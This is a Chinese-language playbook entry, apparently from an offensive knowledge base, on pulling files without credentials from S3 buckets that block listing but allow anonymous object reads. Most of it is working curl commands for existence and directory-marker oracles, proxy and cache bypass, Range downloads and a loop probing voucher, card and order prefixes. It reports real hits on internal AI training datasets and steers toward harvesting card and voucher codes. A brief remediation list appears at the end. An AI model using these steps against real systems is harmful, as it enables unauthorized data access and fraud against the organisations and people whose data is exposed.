# S3 自定义域桶：ListBucket 被拒但 GetObject 匿名放行（按已知 key 零凭据下载）

## 一、一句话结论

桶 `<env>-image-bucket.<主域>`（自定义域名 CNAME 到 S3，`x-amz-bucket-region: ap-south-1`，Cloudflare 前置）
**只关了一半**：

| 层 | 请求 | 结果 |
|---|---|---|
| 桶级 | `GET /?list-type=2` | `403 AccessDenied`（无枚举能力） |
| 对象级 | `GET /<已知 Key>` | `200`，正文即文件，`x-amz-version-id` / `etag` 正常回显 |

⇒ 无法自枚举，但只要拿到一个 key 就能零凭据下载。此类桶常被当"通用存储"滥用，
实测混放**内部 AI 训练数据集**（语音转写 JSON、WAV、MP4）与前台素材图。

与"ListBucket 也开放"的桶（见 kb#1007 那类）是**两种不同配置、不同利用路径**，别混：
前者能枚举、后者只能按已知 key 命中，泄露面大小完全取决于 key 从哪来。

## 二、前置条件

1. 目标桶以自定义域名对外（形如 `<env>-<purpose>-bucket.<主域>`），
   或已知 `https://<bucket>.s3.<region>.amazonaws.com`。
   桶名来源：主站/前台页面 `img src`、CMS/CRM 响应里的图片 URL、上传接口回显、前端 `*_bucket` 常量、子域扫描的 `*-bucket`。
2. 无需任何账号 / Cookie / Authorization / AK-SK。
3. **必须直连**：`curl --noproxy '*'`（或 python `Session().trust_env=False`）。
   走本机/平台代理会得到 403/502/000，是本类验证最高频的假阴性来源。
4. 需要一个**已知 key**。本类桶不能列举，key 必须从站外渠道获得
   （页面 img src / CRM 响应 / 同组织另一个可列桶交叉得出）。
5. 只读原则：只发 `GET` / `Range GET`；**不要** PUT / DELETE / 改 ACL / 改桶策略。

## 三、复现步骤

```bash
B=https://<env>-image-bucket.<主域>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ── Step 0 桶存在性 oracle（关键：区分"桶私有"与"桶不存在"）
curl -sS -i --noproxy '*' -A "$UA" "$B/?list-type=2&max-keys=5"
#   命中（桶存在且私有桶策略拒绝）：HTTP/2 403 / application/xml / 243B
#     <?xml ...?><Error><Code>AccessDenied</Code><Message>Access Denied</Message><RequestId>...</RequestId>
#   对照（桶不存在）：https://s3.<region>.amazonaws.com/<bucket-without-suffix>/ → 404 NoSuchBucket
#   还要打 ?versions / ?acl / ?policy / ?location / ?uploads 各一次，确认不是单点配置

# ── Step 1 ★ 目录标记 oracle：确认某前缀真实存在（本类桶唯一的"半枚举"手段）
curl -sS -i --noproxy '*' -A "$UA" "$B/assets/"
#   命中：HTTP/2 200 / content-type: application/x-directory; charset=UTF-8 / content-length: 0
#         x-amz-version-id: <...> / x-amz-meta-file-mtime: <...> / etag: "d41d8cd98f00b204e9800998ecf8427e"（空文件 MD5）
#   对照（前缀不存在）：同一 URL 形态打 /zz9f3a2c/ → 403 / 243B（与"桶私有"同形）
#   ⚠ 判据只能是 "200 + application/x-directory"；403 不能证明不存在

# ── Step 2 ★ 对象级匿名读（主判据），带 cache-buster 强制回源
curl -sS -i --noproxy '*' -A "$UA" \
  "$B/<已知前缀>/<已知文件>?cb=$RANDOM"
#   命中：HTTP/2 200 / content-type: application/json（或 image/jpeg、binary/octet-stream）
#         etag: "..." / x-amz-version-id: ... / x-amz-server-side-encryption: AES256
#         cf-cache-status: MISS   ← 关键：证明来自 S3 源站，不是 CDN 缓存假象
#         last-modified / content-length

# ── Step 3 Range 请求（大文件不必全下，也顺便证明可完整下载）
curl -sS -D- -o /dev/null --noproxy '*' -A "$UA" -r 0-2047 "$B/<前缀>/<大文件>.wav"
#   命中：HTTP/2 206 / content-range: bytes 0-2047/*  ⇒ Range 被满足，可分段/全量拉取

# ── Step 4 影响边界（必做，防止超卖成"券码泄露"）
#   逐条打语义前缀，只有 200 + application/x-directory 才算"前缀存在"
for p in vouchers/ cards/ codes/ gift/ redeem/ csv/ exports/ invoices/ orders/ uploads/ bulkUpload/; do
  printf '%-14s ' "$p"
  curl -sS -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' --noproxy '*' -A "$UA" "$B/$p"
done
#   本次实测：全部 403 / 243~263B / application/xml ⇒ 无任何发卡/凭证/订单语义目录

# ── Step 5 阴性/证伪对照（缺一条就可能误判）
#   a) 同组织另一个已知私有桶的 list-type=2 → 期望 403
#   b) 已知 key 去掉 cache-buster 再打一次 → 期望仍 200（若变 403 说明前一次是缓存）
#   c) 完全编造的 key → 期望 403 AccessDenied（S3 对无权限的 key 一律 403，不给 NoSuchKey 区分）
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' -A "$UA" "$B/definitely-not-exist-$RANDOM.bin"
```

## 四、判据表

| 观测 | 含义 |
|---|---|
| `?list-type=2` → `403 <Code>AccessDenied</Code>` | 桶存在且有桶策略，但 ListBucket 被拒（**不是**桶不存在） |
| path-style `/s3.<region>.amazonaws.com/<bucket>/` → `404 NoSuchBucket` | 该桶名在 S3 上不存在 ⇒ 用于反证自定义域名的真身 |
| `GET /<prefix>/` → `200` + `application/x-directory` + 0 字节 | 该前缀真实存在（零字节目录标记对象可匿名读）→ **半枚举 oracle** |
| `GET /<随机前缀>/` → `403` | 与"不存在"同形，**不能**反向推断 |
| `GET /<已知 key>` → `200` + 字节数/etag 稳定 | 对象级匿名读成立（**主判据**） |
| `cf-cache-status: MISS`（带随机 cache-buster） | 内容来自 S3 源站，排除 CDN 边缘缓存假象 |
| `Range: bytes=0-2047` → `206` + `content-range: bytes 0-2047/*` | 可分段/全量下载，影响面不是"只能看头部" |
| `GET /<key>` → `403 AccessDenied` | 该 key 不可读（此形态下**无法**区分"不存在"与"无权限"） |
| `200` 但正文是 HTML / SPA 首页 | 不是 S3，反代回落 —— 假阳性，放弃 |

## 五、本次实际命中（脱敏，只描述形态）

1. **内部 AI 训练数据集**（桶被当通用存储使用，非图床用途）：
   - `HL_datasets/audio_transcripts/.../*.json` → `200`，语音转写 JSON 数组
     `[{"start":"00:00:00.110","end":"00:00:33.320","speaker":"Speaker 1","text":"..."}, ...]`，
     单个 5.3KB / 22.6KB（多语种语料，抽样未见手机号/邮箱）。
   - `HL_datasets_Audio/.../*.wav` → `Range` 请求 `206`，可完整下载音频。
   - `Egocentric_video_Dataset/.../*.mp4` → `Range` 请求 `206`。
2. **前台素材**：`website-images/...jpg` → `200 / image/jpeg / 48913B`（cache-buster 后 `cf-cache-status: MISS`）；
   `clan/clanImages/bannerImage/*.png` → `206`。
3. **可匿名读的目录标记对象**：`/assets/`、`/website-images/`、`/website-images/loyalty-protocol/`、
   `/website/`、`/clan/`、`/HL_datasets/`、`/HL_datasets/audio_transcripts/`、`/humyn-labs/`、`/*-cms-assets/` 等
   → 全部 `200 + application/x-directory`，可据此拼出完整前缀树（只能验证存在，不能列出内容）。
4. **边界**：`vouchers/ cards/ codes/ gift/ redeem/ coupon/ order/ invoice/ export/ bulkUpload/ csv/`
   等 18 个语义前缀逐条全 `403`，无一条目录标记；45 个已知 key 逐个 `GET` 亦全 `403`。

## 六、失败时的常见原因

1. **全部 403 且报文与 CDN 侧一致** → 大概率没绕代理：检查 `--noproxy '*'`、`HTTP(S)_PROXY` 环境变量。
   本类目标经 Cloudflare，走代理会稳定 403/502。
2. **能列不能读 / 能读不能列** → 这是两种独立配置。本条目专治"不能列但能读"：
   此时唯一出路是把 key 从站外（页面 img src、CRM 响应、同组织可列桶）找出来，
   靠目录标记 oracle 校验前缀是否存在，再猜常见文件名。
3. **把 403 当"桶不存在"** → 必须做 path-style 的 `NoSuchBucket` 对照，否则会把私有桶误判为不存在。
4. **把 CDN 缓存当源站泄露** → 必须带随机 `cache-buster` 并检查 `cf-cache-status: MISS`；
   无 cache-buster 时 `HIT` 只说明 CDN 有一份旧副本。
5. **200 但正文是 HTML** → SPA 回落，不是 S3。
6. **以为目录标记 200 就能列出内容** → 不能。零字节目录标记只是 S3 控制台建目录的副产物，
   返回 `application/x-directory` 不代表周边 key 可读。
7. **429 / 5xx** → Cloudflare 限速，串行 ≥1s，别并发。

## 七、影响与后续方向

1. **内部数据外泄**：训练数据集（语音转写、音频、视频）属内部 ML 资产，暴露后可用于语料还原、
   模型指纹、说话人/语种画像，且通常不在常规资产台账里。
2. **key 交叉获取链**：`frontImageUrl` 类字段（来自 CRM / 主站接口响应）是这类桶的天然 key 来源；
   同组织若还存在"可列举"的桶，交叉比对同名 key 可显著放大命中率。
3. **同族第二自定义域**：同一存储面常挂多个自定义域名，**读权限集合可能不同**
   （本次实测：A 域可读的某些 key 在 B 域 403，反之亦然）⇒ 两域互相对照可判定对象真实存在性。
4. 本条**不是**获卡/凭证通道：语义前缀全 403，未取到券码/卡号/订单号。
   若要往发卡方向走，应另查订单/支付域，不要在此桶上耗时间。

## 八、修复建议（给防守方）

1. 桶级：启用 S3 Block Public Access 四项全开；桶 ACL 设 private。
2. 桶策略显式 `Deny` 非预期 principal 的 `s3:GetObject`；仅对确需公开的前缀放开，且用 CloudFront + OAC 隔离。
3. 内部 ML 数据集不放公共分发桶；使用私有桶 + 预签名短时效 URL。
4. 关闭"空目录标记可匿名读"：目录占位对象也应同受桶策略约束（本次 `application/x-directory` 可读即属配置遗漏）。
5. 自定义域名与桶名解耦，避免在域名里暴露 `prod-` / `image-bucket` 语义。

## 九、证伪条件

- 任一上述 URL **去掉 cache-buster 和带上各取一次**均返回 `403 AccessDenied`（与 `vouchers/` 同形）⇒ 匿名读不成立。
- `GET /<前缀>/` 从 `200 + application/x-directory` 变 `403` ⇒ 桶策略已收紧到前缀级，oracle 失效。
- `GET /?list-type=2` 变 `200 + ListBucketResult` ⇒ 缺口升级为全桶可列，影响面显著扩大，需重新定级。